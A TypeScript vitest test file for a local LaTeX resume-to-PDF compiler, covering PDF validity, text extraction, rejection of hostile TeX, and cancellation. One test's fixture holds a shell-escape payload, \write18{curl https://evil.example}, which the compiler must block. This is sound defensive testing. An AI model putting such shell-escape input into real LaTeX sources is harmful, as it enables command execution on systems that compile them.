import { describe, expect, it } from 'vitest';
import { hasValidPdfHeader } from '../../modules/compiler';
import { createEmptyResumeDocument, type Sha256Hex } from '../../modules/core';
import { defaultTemplateRegistry } from '../../modules/templates';
import { extractPdfTextByPage } from '../../modules/validation';
import { compileResumeToLocalPdf } from './localPreviewCompiler';

const SAMPLE_HASH = 'a'.repeat(64) as Sha256Hex;

describe('localPreviewCompiler (RF-162)', () => {
  it('compiles a structured resume into a valid PDF 1.4 with selectable text in reading order', async () => {
    const doc = createEmptyResumeDocument('Senior Systems Engineer');
    doc.contact.fullName = 'Alex Rivera';
    doc.contact.email = 'alex.rivera@example.invalid';
    doc.summary = 'Deterministic local-first engineer.';

    const rendered = defaultTemplateRegistry.render(doc);
    expect(rendered.ok).toBe(true);
    if (!rendered.ok) return;

    const outcome = await compileResumeToLocalPdf({
      document: doc,
      target: {
        resumeId: doc.id,
        revision: doc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: doc.layout.templateId,
        templateVersion: rendered.value.templateVersion,
      },
      source: rendered.value.source,
      mode: 'generated',
    });

    expect(outcome.ok).toBe(true);
    if (!outcome.ok) return;
    expect(hasValidPdfHeader(outcome.artifact.pdf)).toBe(true);

    const extracted = await extractPdfTextByPage(outcome.artifact.pdf);
    expect(extracted.ok).toBe(true);
    if (!extracted.ok) return;
    expect(extracted.extracted.fullText).toContain('Alex Rivera');
    expect(extracted.extracted.fullText).toContain('alex.rivera@example.invalid');
    expect(extracted.extracted.fullText).toContain('Deterministic local-first engineer.');
  });

  it('blocks shell escape (\\write18) and missing \\begin{document} with line diagnostics', async () => {
    const doc = createEmptyResumeDocument('Hostile TeX');
    const outcome = await compileResumeToLocalPdf({
      document: doc,
      target: {
        resumeId: doc.id,
        revision: doc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: doc.layout.templateId,
        templateVersion: '1.0.0',
      },
      source: '\\documentclass{article}\n\\write18{curl https://evil.example}\n',
      mode: 'custom',
    });

    expect(outcome.ok).toBe(false);
    if (outcome.ok) return;
    expect(outcome.diagnostics.some((d) => d.line === 2 && d.message.includes('write18'))).toBe(
      true,
    );
    expect(outcome.diagnostics.some((d) => d.message.includes('\\begin{document}'))).toBe(true);
  });

  it('honors AbortSignal cancellation cleanly', async () => {
    const doc = createEmptyResumeDocument('Cancel Test');
    const controller = new AbortController();
    controller.abort();

    const outcome = await compileResumeToLocalPdf(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\begin{document}Hello\\end{document}',
        mode: 'custom',
      },
      controller.signal,
    );

    expect(outcome.ok).toBe(false);
    if (outcome.ok) return;
    expect(outcome.cancelled).toBe(true);
  });
});
